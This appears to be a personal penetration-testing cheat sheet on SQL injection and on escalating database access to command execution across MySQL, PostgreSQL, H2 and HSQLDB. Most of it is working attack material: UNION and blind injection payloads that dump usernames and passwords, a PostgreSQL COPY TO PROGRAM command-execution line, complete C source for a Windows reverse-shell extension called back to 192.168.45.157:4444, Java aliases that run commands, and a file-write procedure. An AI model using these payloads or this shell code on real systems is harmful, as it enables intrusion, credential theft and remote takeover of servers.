# SQL Injection

Useful resource: [https://portswigger.net/web-security/sql-injection/cheat-sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

DB version query:

```sql
Microsoft, MySQL : SELECT @@version

Oracle: SELECT * FROM v$version

PostgreSQL: SELECT version()

SQLite: sqlite_version()
```

Get database name:

```sql
0 UNION SELECT 1,2,database()
```

Get list of tables in db:

```sql
0 UNION SELECT 1,2, group_concat(table_name) FROM information_schema.tables WHERE table_schema = 'sqli_one
```

Get list of columns in table:

```sql
0 UNION SELECT 1,2,group_concat(column_name) FROM information_schema.columns WHERE table_name = 'staff_users'
```

Extract information:

```sql
0 UNION SELECT 1,2,group_concat(username,':',password SEPARATOR '<br>') FROM staff_users
```


Time based check :

```sql
admin123' UNION SELECT SLEEP(5);--
```

Note: If no delay is returned, the number of columns could be wrong.


In **UNION-based SQLi**, the columns types must match; NULL is convertable in any (nullable) type and it's useful to enumerate the correct number of columns.

```sql
' UNION SELECT NULL,NULL,NULL--
```


When dealing with **ORACLE** DBs, every SELECT query must be accompanied by the FROM clause and it has to specify a valid table:

```sql
' UNION SELECT NULL FROM DUAL--
```

With **Blind SQLi** sometimes no feedback is returned regardless of whether the query returns any data. In these cases could be useful to trigger conditional errors; ery often, an unhandled error thrown by the database causes some difference in the application's response, such as an error message.

```sql
xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a 
xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a
```

Turn visible some Blind SQLi results - applicable when there's a database error pattern disclosure:

```sql
CAST((SELECT example_column FROM example_table) AS int)
```

## MySQL

Exfiltrate all table's columns names with one query:

```sql
SELECT GROUP_CONCAT(`column_name`) FROM information_schema.columns WHERE table_name="<target table>"
```

Get column collation name (useful when receiving `Illegal mix of collations for operation 'UNION'` error):

```sql
SELECT COLLATION_NAME from information_schema.columns WHERE TABLE_NAME="<target table>" and COLUMN_NAME="<target column>"
```

Use collate for column:

```sql
SELECT <target column> COLLATE "utf8mb4_general_ci";
```

Case sensitive `LIKE`:

```sql
SELECT <target column> WHERE <attribute> LIKE BINARY 'test%'
```

## PostgreSQL

When single quotes and double quotes are escaped, it' possible to use double dollar `$$` as string terminator:

```sql
SELECT $$hello$$
```

It's also possible define custom tags as follows:

```sql
SELECT $mytag$hello$mytag$
```

Execute system commands with `COPY`;  this command can also copy data to or from a program or command if the database user has the `pg_execute_server_program` role.

```sql
COPY (select 'a') TO PROGRAM '<COMMAND>' 
```

### Large Objects

Large Objects are useful when dealing with binary format files such as PDFs, EXEs, DLLs, etc.

- `copy_to` is not suitable.

PostgreSQL stores large objects by splitting them into chunks of 2KB each. These chunks are stored as separate rows in the `pg_largeobject` table. Each chunk corresponds to a "page" identified by a `pageno` (page number). The size of each page is limited to `2048` bytes (2KB), which is defined by the constant `LOBLKSIZE`.


Create a large object from a file as follows:

```sql
-- Without specifying loid* - random loid in return
select lo_import('<path to file>');
-- Specifying loid
select lo_import('<path to file>', <loid>);
```

\*`loid` is a number that identifies the large object. If not specified, it's random.

Verify existing large objects:

```sql
select loid, pageno, encode(data, 'escape') from pg_largeobject;

-- or
\lo_list
```

Update large object:

```sql
update pg_largeobject set data=decode('<b64 data>', 'base64') where loid=<loid> and pageno=<page number>;

update pg_largeobject set data=decode('<hex data>', 'hex') where loid=<loid> and pageno=<page number>;
```

Add new page to large object:

```shell
INSERT INTO PG_LARGEOBJECT (loid, pageno, data) VALUES (<loid>, <page>, decode('<b64 data>', 'base64'))
```

Export large object to file:

```sql
select lo_export(<loid>, '<output path>');
```

Delete large object:

```sql
SELECT lo_unlink(<loid>)

-- or
\lo_unlink <loid>
```

### Custom Extension

Directory Structure:

```
myext/
  ├── myext.c           -- C code
  ├── myext.control     -- extension metadata
  ├── sql/
  │    └── myext--1.0.sql  -- SQL wrapper
  └── Makefile
```

Makefile:

```makefile
MODULES = myext
EXTENSION = myext
DATA = sql/myext--1.0.sql
PG_CONFIG = pg_config
PGXS := $(shell $(PG_CONFIG) --pgxs)
include $(PGXS)
```

Control file:

```
# myext extension
comment = 'Example C extension'
default_version = '1.0'
relocatable = true
```

SQL definition file:

```sql
CREATE FUNCTION myextfunc(integer, integer)
RETURNS integer
AS 'MODULE_PATHNAME', 'myextfunc'
LANGUAGE C IMMUTABLE STRICT;
```

Extension:

```c
#include "postgres.h"
#include "fmgr.h"

PG_MODULE_MAGIC;

/*
 * Example function: myextfunc(a, b)
 * Adds two integers.
 */

PG_FUNCTION_INFO_V1(myextfunc);

Datum
myextfunc(PG_FUNCTION_ARGS)
{
	// Integer input
    int32 a = PG_GETARG_INT32(0);
    int32 b = PG_GETARG_INT32(1);
	
	// Return Int
    PG_RETURN_INT32(a + b);
    
    // String input
    //char *input = text_to_cstring(PG_GETARG_TEXT_PP(0));
    
    // Return 
    //char output[] = "Done\0";
    //PG_RETURN_CSTRING(char) 
}

```

Build & Install:

```shell
make
sudo make install
```

Load and run the extension:

```sql
CREATE OR REPLACE FUNCTION myextfunc(integer, integer) RETURNS void AS "<ddl path>", "<function name>" LANGUAGE C STRICT;
SELECT myextfunc(1, 3);
```

#### Examples

Windows reverse shell:

```c
#define _WINSOCK_DEPRECATED_NO_WARNINGS
#include "postgres.h"
#include <string.h>
#include "fmgr.h"
#include "utils/geo_decls.h"
#include <stdio.h>
#include <winsock2.h>
#include "utils/builtins.h"
#pragma comment(lib, "ws2_32")

#ifdef PG_MODULE_MAGIC
PG_MODULE_MAGIC;
#endif

/* Add a prototype marked PGDLLEXPORT */
PGDLLEXPORT Datum connect_back(PG_FUNCTION_ARGS);
PG_FUNCTION_INFO_V1(connect_back);

WSADATA wsaData;
SOCKET s1;
struct sockaddr_in hax;
char ip_addr[16];
STARTUPINFO sui;
PROCESS_INFORMATION pi;

Datum
connect_back(PG_FUNCTION_ARGS)
{

	/* convert C string to text pointer */
#define GET_TEXT(cstrp) \
   DatumGetTextP(DirectFunctionCall1(textin, CStringGetDatum(cstrp)))

	/* convert text pointer to C string */
#define GET_STR(textp) \
  DatumGetCString(DirectFunctionCall1(textout, PointerGetDatum(textp)))

	char *target_addr = text_to_cstring(PG_GETARG_TEXT_PP(0));
	int32 target_port = PG_GETARG_INT32(1);

	WSAStartup(MAKEWORD(2, 2), &wsaData);
	s1 = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, (unsigned int)NULL, (unsigned int)NULL);

	hax.sin_family = AF_INET;
	hax.sin_port = htons(target_port);
	
	inet_aton(target_addr, &hax.sin_addr.s_addr);

	WSAConnect(s1, (SOCKADDR*)&hax, sizeof(hax), NULL, NULL, NULL, NULL);

	memset(&sui, 0, sizeof(sui));
	sui.cb = sizeof(sui);
	sui.dwFlags = (STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW);
	sui.hStdInput = sui.hStdOutput = sui.hStdError = (HANDLE)s1;

	CreateProcess(NULL, "cmd.exe", NULL, NULL, TRUE, 0, NULL, NULL, &sui, &pi);
	PG_RETURN_VOID();
}
```

```sql
create or replace function connect_back(text, integer) returns void as "<dll path>", "connect_back" language C strict;
SELECT connect_back("192.168.45.157", 4444);
```
## H2 SQLi to RCE

Define a user-defined function (alias) running Java code.

Alias returning command output as string; useful when performing UNION based SQLi:

```sql
CREATE ALIAS EXEC AS 'String e(String cmd) throws java.io.IOException {java.lang.Runtime rt= java.lang.Runtime.getRuntime();java.lang.Process process = rt.exec(cmd);java.io.BufferedReader reader = new java.io.BufferedReader(new java.io.InputStreamReader(process.getInputStream()));java.lang.StringBuilder builder = new java.lang.StringBuilder();String line = null;while ( (line = reader.readLine()) != null) {builder.append(line);}; return builder.toString();}'
```

Alias running a command without returning any input:

```sql
CREATE ALIAS EXEC AS 'void e(String cmd) throws java.io.IOException {java.lang.Runtime rt= java.lang.Runtime.getRuntime();rt.exec(cmd);}'
```

**Note**: it's possible to use `$$` as string delimiter instead of `'`.

## HSQLDB

SQLDB (HyperSQL DataBase) is a relational database management system written in Java. It supports a wide range of SQL standards and can run in-memory or in server mode. It is often used in Java applications for lightweight database needs.

- HSQLDB ommonly port is `9001`.
- It's possible to connect to an HSQLDB instance using the HSQLDB client tool, which is included in the `hsqldb.jar` file downloadable from the official [HSQLDB website](https://sourceforge.net/projects/hsqldb/files/hsqldb/).


```bash
java -cp hsqldb.jar org.hsqldb.util.DatabaseManagerSwing --url jdbc:hsqldb:hsql://<target host>:9001/CRX --user <user> --password <password>
```

HSQLDB servers rely on **Access Control Lists (ACLs)** or network layer protections to restrict access beyond usernames and passwords:

- ACLs may be defined in `.properties`  files.

HSQLDB supports custom Java routines, which means you can execute Java code from within the database. This feature can be leveraged for advanced actions like limited remote code execution.

- Beside Standard Java Libraries, Java routines can use all static methods in libraries that are currently loaded in the classpath. 

Create a custom function that return currently system properties:

```sql
/* Create the function*/
 CREATE FUNCTION systemprop(IN key VARCHAR) RETURNS VARCHAR 
  LANGUAGE JAVA 
  DETERMINISTIC NO SQL
  EXTERNAL NAME 'CLASSPATH:java.lang.System.getProperty'

/* Retrieve classpath*/
VALUES(systemprop('java.class.path'))

/* Retrieve classpath*/
VALUES(systemprop('user.dir'))
```

Invoked methods must follow these requirements:

- The method must be static.
- The method parameters must be primitives or types that map to SQL types.
- The method must return a primitive, an object that maps to a SQL type, or _void_.
- The method must run code directly or write files to the system.

File write custom procedure using `com.sun.org.apache.xml.internal.security.utils.JavaUtils.writeBytesToFilename`:

```sql
/* Define file write procedure*/
CREATE PROCEDURE writeBytesToFilename(IN paramString VARCHAR, IN paramArrayOfByte VARBINARY(1024)) 
  LANGUAGE JAVA 
  DETERMINISTIC NO SQL
  EXTERNAL NAME 'CLASSPATH:com.sun.org.apache.xml.internal.security.utils.JavaUtils.writeBytesToFilename'
  
/* Invoke the procedure - data is ASCII HEX encoded*/
call writeBytesToFilename('test.txt', cast ('497420776f726b656421' AS VARBINARY(1024)))
```
